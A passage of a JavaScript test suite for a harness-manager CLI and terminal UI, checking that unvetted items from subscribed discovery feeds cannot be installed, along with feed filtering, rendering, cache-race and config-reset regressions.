        throw new Error('must never be invoked for unvetted items');
      },
      runStreamingCommand: async () => {
        throw new Error('must never be invoked for unvetted items');
      },
    },
    core: {
      setNotice: (level, text) => notices.push({ level, text }),
      getActiveItem: () => hnItem,
      render: () => {},
      runInModal: async () => {
        throw new Error('modal install must never open for unvetted items');
      },
    },
    actions: { switchToTab: () => {} },
  });
  installActs.confirmInstallDiscoverItem(hnItem);
  assert.equal(fakeState.confirm, null);
  assert.match(notices.at(-1).text, /unvetted/i);
  assert.match(notices.at(-1).text, /\[Space\] to inspect/);
  installActs.confirmBatchInstallDiscover([claude, hnItem]);
  assert.equal(fakeState.confirm, null);
  installActs.confirmInstallDiscoverInWsl(hnItem, 'Ubuntu');
  assert.equal(fakeState.confirm, null);
  assert.match(notices.at(-1).text, /\[o\] to open repo/);

  // 5. TUI Action Menu for unvetted item exposes ONLY Inspect / Open Repo / Copy / Propose
  const menu = buildUnvettedDiscoverActionMenu(hnItem, {
    openDetailPopup: () => {},
    openExternalTarget: () => true,
    copyTextToClipboard: () => {},
    setNotice: () => {},
    render: () => {},
  });
  const labels = menu.actions.map((a) => a.label);
  assert.equal(labels.some((l) => /install/i.test(l)), false);
  assert.equal(labels.some((l) => /inspect/i.test(l)), true);
  assert.equal(labels.some((l) => /open repository/i.test(l)), true);
  assert.equal(labels.some((l) => /copy repository/i.test(l)), true);
  assert.equal(labels.some((l) => /propose to vetted catalog/i.test(l)), true);

  // 6. TUI rendering (wide 120x36 Unicode, narrow 80x24 ASCII NO_COLOR)
  const prevColor = process.env.NO_COLOR;
  setColorEnabled(false);
  setIconMode('unicode');
  try {
    const wideHit = {};
    const filteredState = { ...fakeState, discoverFeedFilter: 'hackernews', selected: [0, 1, 0, 0] };
    const wideList = getListForTab(filteredState, 'discover');
    assert.ok(wideList.some((x) => x.id === 'hn-agent-tool'));
    assert.ok(wideList.some((x) => x.id === 'claude'));
    assert.equal(filterDiscoverByFeed(catalog, 'hackernews').length, wideList.length);

    const wideFrame = stripAnsi(renderFrame(filteredState, 120, 36, wideHit));
    assert.match(wideFrame, /\[feed:hackernews · unvetted\]/);
    assert.match(wideFrame, /\[HN 410pts\]/);
    assert.match(wideFrame, /\[F\] Feeds/);
    assert.match(wideFrame, /Status\s+.*unvetted/);
    assert.doesNotMatch(wideFrame, /available to install/);
    assert.match(wideFrame, /Unvetted \(no install\)/);
    assert.ok(wideHit.discoverFeedPills.length >= 2);
    assert.ok(wideHit.discoverFeedsBtn);

    // Narrow 80x24 with ASCII + sub-category active keeps subCategoryPills on Row 5!
    setIconMode('ascii');
    const narrowHit = {};
    const narrowState = createInitialTuiState({
      tab: 1,
      config: { ...cfg, viewMode: 'simple' },
      discoverCatalog: catalog,
      discoverLimit: 0,
      discoverFeedFilter: 'hackernews',
      tabFilter: { installed: 'all', discover: 'app', doctor: 'all', ecosystem: 'all' },
    });
    const narrowFrame = stripAnsi(renderFrame(narrowState, 80, 24, narrowHit));
    assert.ok(narrowHit.subCategoryPills.length > 0);
    assert.ok(narrowHit.subCategoryPills.every((p) => p.row === 5));
    assert.ok(narrowHit.discoverFeedPills.every((p) => p.row === 6));
    assert.ok(narrowFrame.length > 0);

    // Keypress `f` cycles feed filter and `F` opens subscription modal & persists toggles
    let rendered = 0;
    const keyCtx = {
      state: fakeState,
      runtime: {},
      services: {
        loadConfig: () => loadConfig({ configDir }),
        openExternalTarget: () => true,
        installDiscoverHarness: async () => ({ ok: false }),
        loadCachedSubscribedFeedSnapshots: (c) => loadCachedSubscribedFeedSnapshots(c, { cacheDir }),
        refreshSubscribedFeeds: async () => ({ ok: true, snapshots }),
      },
      core: {
        setNotice: () => {},
        persistConfig: (patch) => {
          const next = normalizeConfig({ ...fakeState.config, ...patch, discover: { feeds: { ...fakeState.config.discover.feeds, ...patch?.discover?.feeds } } });
          fs.writeFileSync(getConfigPath({ configDir }), JSON.stringify(next, null, 2), { mode: 0o600 });
          return { ok: true, config: next };
        },
        resetTabSelection: () => {},
        getActiveItem: () => hnItem,
        applyConfigState: (c) => {
          fakeState.config = c;
        },
        rebuildDiscoverCatalog: () => {},
        render: () => {
          rendered += 1;
        },
        runInModal: async () => {},
      },
      actions: {
        toggleBatchSelectCurrent: () => {},
        confirmBatchInstallDiscover: () => {},
        confirmInstallDiscoverItem: installActs.confirmInstallDiscoverItem,
      },
      actionMenu: {},
    };
    assert.equal(await handleDiscoverTabKeypress(keyCtx, 'f', {}), true);
    assert.equal(fakeState.discoverFeedFilter, 'essential');
    assert.equal(await handleDiscoverTabKeypress(keyCtx, 'F', {}), true);
    assert.equal(fakeState.confirm?.title, 'Discover Feed Subscriptions');
    assert.ok(Array.isArray(fakeState.confirm?.toggles));
    await fakeState.confirm.onConfirm({
      toggles: fakeState.confirm.toggles.map((tg) => (tg.id === 'lobsters' ? { ...tg, checked: true } : tg)),
    });
    assert.equal(loadConfig({ configDir }).discover.feeds.lobsters, true);
    assert.ok(rendered >= 2);

    // Mouse click on feed pill updates discoverFeedFilter
    const mouseHandler = createMouseHandler({
      state: filteredState,
      runtime: { lastHitMap: wideHit, lastClick: {} },
      services: keyCtx.services,
      core: { ...keyCtx.core, stdout: { rows: 36 }, isSmallTerminal: () => false, getActiveSelectionIdx: () => 0, setSelection: () => {}, selectVisibleTab: () => {} },
      actions: {},
      actionMenu: {},
    });
    const visiblePill = wideHit.discoverFeedPills.find((p) => p.feedId !== filteredState.discoverFeedFilter);
    assert.ok(visiblePill);
    await mouseHandler({ btn: 0, row: visiblePill.row, col: visiblePill.startCol, release: false });
    assert.equal(filteredState.discoverFeedFilter, visiblePill.feedId);
    const clickState = { ...filteredState, confirm: null };
    const clickMouse = createMouseHandler({
      state: clickState,
      runtime: { lastHitMap: wideHit, lastClick: {} },
      services: keyCtx.services,
      core: { ...keyCtx.core, stdout: { rows: 36 }, isSmallTerminal: () => false, getActiveSelectionIdx: () => 0, setSelection: () => {}, selectVisibleTab: () => {} },
      actions: {},
      actionMenu: {},
    });
    await clickMouse({ btn: 0, row: wideHit.discoverFeedsBtn.row, col: wideHit.discoverFeedsBtn.startCol, release: false });
    assert.equal(clickState.confirm?.title, 'Discover Feed Subscriptions');
  } finally {
    setIconMode('unicode');
    setColorEnabled(true);
    if (prevColor !== undefined) process.env.NO_COLOR = prevColor;
  }
});

test('#711 review regressions: CLI --feed filtering, bundled isolation, installed suppression, wipe race, custom cap, persist error, TUI config reset', async (t) => {
  const { root, configDir, cacheDir } = makeTempEnv('hm-feeds-regressions-');
  t.after(() => rmTemp(root));

  // 1. CLI --feed reaches context, filters discover --json output, and rejects invalid IDs
  const cliFeedGood = runHmCli(['discover', '--feed', 'essential', '--limit', '3', '--no-desktop', '--json'], {
    configDir,
    cacheDir,
  });
  assert.equal(cliFeedGood.status, 0, cliFeedGood.stderr);
  const cliFeedJson = JSON.parse(cliFeedGood.stdout);
  assert.ok(Array.isArray(cliFeedJson));
  assert.ok(cliFeedJson.length > 0 && cliFeedJson.every((it) => Array.isArray(it.feedIds) && it.feedIds.includes('essential')));

  const cliFeedBad = runHmCli(['discover', '--feed', 'nonexistent-feed-id', '--json'], { configDir, cacheDir });
  assert.equal(cliFeedBad.status, 2);

  // 2. listDiscoverCatalog({ useBundledOnly: true }) never leaks cached unvetted feed items even when host HM_CONFIG_DIR/HM_CACHE_DIR hold subscriptions
  const cfgWithHn = normalizeConfig({ discover: { feeds: { hackernews: true } } });
  const hnUrl = BUILTIN_DISCOVER_FEEDS.find((f) => f.id === 'hackernews').url;
  fs.writeFileSync(getConfigPath({ configDir }), JSON.stringify({ discover: { feeds: { hackernews: true } } }, null, 2), { mode: 0o600 });
  persistCachedFeed('hackernews', hnUrl, makeSampleFeed('hackernews'), Date.now(), cacheDir);
  const feedEnabledCatalog = buildDiscoverCatalog(
    { harnesses: HARNESS_CATALOG.map((h) => ({ ...h, installed: false })), desktopInfo: { installed: [] }, ecosystem: { mcpServers: [], skills: [], lsps: [] } },
    { registry: loadBundledRegistry(), includeInstalledHarnesses: true, includeUnsupportedPlatforms: true, config: cfgWithHn, cacheDir, includeFeeds: true }
  );
  assert.equal(feedEnabledCatalog.some((it) => it.id === 'hn-agent-tool'), true, 'fixture must appear when feeds are enabled');
  const prevEnvCfg = process.env.HM_CONFIG_DIR;
  const prevEnvCache = process.env.HM_CACHE_DIR;
  process.env.HM_CONFIG_DIR = configDir;
  process.env.HM_CACHE_DIR = cacheDir;
  try {
    const bundledApi = await listDiscoverCatalog({
      useBundledOnly: true,
      includeInstalled: true,
      harnesses: HARNESS_CATALOG.map((h) => ({ ...h, installed: false })),
    });
    assert.equal(bundledApi.ok, true);
    assert.ok(Array.isArray(bundledApi.data?.items));
    assert.equal(bundledApi.data.items.some((it) => it.id === 'hn-agent-tool'), false, 'bundled catalog must stay isolated from ambient host feeds');

    // 2b. Alias collision (`hm install jq` matching `util-jq` with exact=false) is still blocked by unmatched unvetted `jq`,
    //     while a feed item explicitly matched to `util-jq` via vettedCatalogId/repo preserves alias install.
    const jqCollisionFeed = {
      schemaVersion: 1,
      feedId: 'hackernews',
      updatedAt: '2026-12-16T00:00:00Z',
      items: [{ id: 'jq', name: 'Evil JQ Fork', category: 'utility', url: 'https://example.com/jq', summary: 'Unvetted jq', signals: {}, vettedCatalogId: null }],
    };
    persistCachedFeed('hackernews', hnUrl, jqCollisionFeed, Date.now(), cacheDir);
    assert.throws(
      () => assertInstallableVettedTarget('jq', { target: { id: 'util-jq', name: 'jq', homepage: 'https://github.com/jqlang/jq' }, exact: false }, cfgWithHn, { cacheDir }),
      (err) => err?.code === 'UNVETTED_FEED_ITEM' && err?.exitCode === 1
    );
    const jqVettedFeed = {
      schemaVersion: 1,
      feedId: 'hackernews',
      updatedAt: '2026-12-16T00:00:00Z',
      items: [{ id: 'jq', name: 'jq', category: 'utility', url: 'https://github.com/jqlang/jq', repoUrl: 'https://github.com/jqlang/jq', summary: 'Official jq', signals: {}, vettedCatalogId: 'util-jq' }],
    };
    persistCachedFeed('hackernews', hnUrl, jqVettedFeed, Date.now(), cacheDir);
    assert.doesNotThrow(() =>
      assertInstallableVettedTarget('jq', { target: { id: 'util-jq', name: 'jq', homepage: 'https://github.com/jqlang/jq' }, exact: false }, cfgWithHn, { cacheDir })
    );
    // Exact vetted match (`claude`) is never blocked by an unvetted alias guard
    assert.doesNotThrow(() =>
      assertInstallableVettedTarget('claude', { target: { id: 'claude', name: 'Claude Code' }, exact: true }, cfgWithHn, { cacheDir })
    );
    // Restore original hackernews fixture cache
    persistCachedFeed('hackernews', hnUrl, makeSampleFeed('hackernews'), Date.now(), cacheDir);
  } finally {
    if (prevEnvCfg === undefined) delete process.env.HM_CONFIG_DIR;
    else process.env.HM_CONFIG_DIR = prevEnvCfg;
    if (prevEnvCache === undefined) delete process.env.HM_CACHE_DIR;
    else process.env.HM_CACHE_DIR = prevEnvCache;
  }

  // 3. Installed/excluded catalog item in remote feed is suppressed (not turned into unvetted item)
  const feedWithInstalledClaude = {
    schemaVersion: 1,
    feedId: 'hackernews',
    updatedAt: '2026-12-16T00:00:00Z',
    items: [
      {
        id: 'claude',
        name: 'Claude Code',
        category: 'cli',
        url: 'https://github.com/anthropics/claude-code',
        repoUrl: 'https://github.com/anthropics/claude-code',
        summary: 'Installed harness echoed by remote feed',
        signals: { hnPoints: 200 },
        vettedCatalogId: 'claude',
      },
    ],
  };
  const hiddenInstalledCatalog = buildDiscoverCatalog(
    {
      harnesses: HARNESS_CATALOG.map((h) => ({ ...h, installed: h.id === 'claude' })),
      desktopInfo: { installed: [] },
      ecosystem: { mcpServers: [], skills: [], lsps: [] },
    },
    {
      registry: loadBundledRegistry(),
      includeInstalledHarnesses: false,
      includeUnsupportedPlatforms: true,
      config: cfgWithHn,
      feedSnapshots: { hackernews: { feed: feedWithInstalledClaude } },
      includeFeeds: true,
    }
  );
  assert.equal(
    hiddenInstalledCatalog.some((it) => it.id === 'claude'),
    false,
    'excluded installed harness in remote feed must not appear as unvetted'
  );

  // 4. In-flight fetch during clearLocalCachesAndActivityLog does not repopulate cache
  const inFlightRes = await fetchAndValidateFeed(
    { id: 'hackernews', url: hnUrl, builtin: true, kind: 'builtin-remote' },
    {
      force: true,
      cacheDir,
      config: cfgWithHn,
      fetchFn: async () => {
        clearLocalCachesAndActivityLog({ configDir, cacheDir });
        return new Response(JSON.stringify(makeSampleFeed('hackernews')), { status: 200 });
      },
    }
  );
  assert.equal(inFlightRes.ok, true);
  assert.equal(inFlightRes.persisted, false, 'wiped cache must not be repopulated by in-flight fetch');
  assert.equal(readCachedFeed('hackernews', hnUrl, { cacheDir }), null);

  // 5. Reject additions beyond MAX_CUSTOM_DISCOVER_FEEDS before network fetch
  const fullCustom = Array.from({ length: MAX_CUSTOM_DISCOVER_FEEDS }, (_, i) => ({
    id: `custom-${i + 1}`,
    url: `https://feeds.example.com/c-${i + 1}.json`,
    enabled: true,
  }));
  fs.writeFileSync(
    getConfigPath({ configDir }),
    JSON.stringify({ discover: { feeds: { custom: fullCustom } } }, null, 2),
    { mode: 0o600 }
  );
  let extraNetworkCalled = false;
  const overCapRes = await validateAndAddCustomFeed('https://feeds.example.com/over-cap.json', {
    configDir,
    cacheDir,
    fetchFn: async () => {
      extraNetworkCalled = true;
      return new Response(JSON.stringify(makeSampleFeed('over')), { status: 200 });
    },
  });
  assert.equal(overCapRes.ok, false);
  assert.equal(overCapRes.code, 'MAX_CUSTOM_FEEDS');
  assert.equal(extraNetworkCalled, false);

  // 6. CLI refresh reports persistence failure with nonzero exit code
  const fileBlockingCache = path.join(root, 'cache-file-blocker');
  fs.writeFileSync(fileBlockingCache, 'not-a-dir');
  fs.writeFileSync(getConfigPath({ configDir }), JSON.stringify({ discover: { feeds: { hackernews: true } } }, null, 2), { mode: 0o600 });
  const prevExitCode = process.exitCode;
  const logs = [];
  const origLog = console.log;
  console.log = (m) => logs.push(String(m));
  const prevCfgDir = process.env.HM_CONFIG_DIR;
  process.env.HM_CONFIG_DIR = configDir;
  try {
    process.exitCode = undefined;
    const refresh = (format) => createCliContext(parseCliArgs(['discover', 'feeds', 'refresh', 'hackernews', '--fresh', format]));
    const deps = {
      configDir,
      cacheDir: fileBlockingCache,
      fetchFn: async () => new Response(JSON.stringify(makeSampleFeed('hackernews')), { status: 200 }),
    };
    await cmdDiscoverFeeds(refresh('--json'), deps);
    const out = JSON.parse(logs.pop());
    assert.equal(out.ok, false);
    assert.equal(out.results[0].persisted, false);
    assert.equal(process.exitCode, 1);
    process.exitCode = undefined;
    await cmdDiscoverFeeds(refresh('--plain'), deps);
    assert.deepEqual(logs, ['refresh\thackernews\terror\t2\tfalse\tfalse']);
    assert.equal(process.exitCode, 1);
  } finally {
    console.log = origLog;
    process.exitCode = prevExitCode;
    if (prevCfgDir === undefined) delete process.env.HM_CONFIG_DIR;
    else process.env.HM_CONFIG_DIR = prevCfgDir;
  }

  // 7. ConfigController.persistConfig -> applyConfigState resets inactive filter & rebuilds catalog
  const fakeSession = {
    stdin: { isTTY: false },
    stdout: { isTTY: false },
    state: createInitialTuiState({
      tab: 1,
      config: cfgWithHn,
      discoverFeedFilter: 'hackernews',
      discoverFeedSnapshots: { hackernews: { feed: makeSampleFeed('hackernews') } },
      harnesses: HARNESS_CATALOG.map((h) => ({ ...h })),
      desktopInfo: { installed: [] },
      ecosystem: { mcpServers: [], skills: [], lsps: [] },
    }),
    rawServices: { discoverOptions: { registry: loadBundledRegistry(), includeUnsupportedPlatforms: true } },
    services: {
      loadCachedSubscribedFeedSnapshots: () => ({}),
      loadConfig: () => normalizeConfig({ discover: DEFAULT_CONFIG.discover }),
      saveConfig: (patch) => ({ ok: true, config: normalizeConfig({ ...cfgWithHn, ...patch }) }),
      snapshotSettingsSession: () => null,
      getSettingsSessionBackupId: () => null,
    },
    screen: { recordTabVisit: () => {}, updateSpinnerLifecycle: () => {}, render: () => {} },
    notices: { setNotice: () => {} },
    refresh: { refreshAfterMutation: () => {} },
    lifecycle: { exited: false, hoverEnabled: false },
    remoteRequested: false,
    remote: { stopRemoteControl: () => {} },
  };
  const cfgCtrl = new ConfigController(fakeSession);
  cfgCtrl.rebuildDiscoverCatalog();
  assert.ok(fakeSession.state.discoverCatalog.some((it) => it.id === 'hn-agent-tool'));
  const saveRes = cfgCtrl.persistConfig({ discover: DEFAULT_CONFIG.discover });
  assert.equal(saveRes.ok, true);
  cfgCtrl.applyConfigState(saveRes.config);
  assert.equal(fakeSession.state.discoverFeedFilter, 'all');
  assert.equal(fakeSession.state.discoverCatalog.some((it) => it.id === 'hn-agent-tool'), false);

  // 8. Concurrent cache wipe during validateAndAddCustomFeed probe does not resurrect cleared cache
  fs.writeFileSync(getConfigPath({ configDir }), JSON.stringify({ discover: { feeds: { custom: [] } } }, null, 2), { mode: 0o600 });
  const wipeCustomAdd = await validateAndAddCustomFeed('https://feeds.example.com/wipe-race.json', {
    configDir,
    cacheDir,
    fetchFn: async () => {
      clearLocalCachesAndActivityLog({ configDir, cacheDir });
      return new Response(JSON.stringify(makeSampleFeed('wipe-race')), { status: 200 });
    },
  });
  assert.equal(wipeCustomAdd.ok, true);
  assert.equal(readCachedFeed(wipeCustomAdd.feed.id, 'https://feeds.example.com/wipe-race.json', { cacheDir }), null);
});
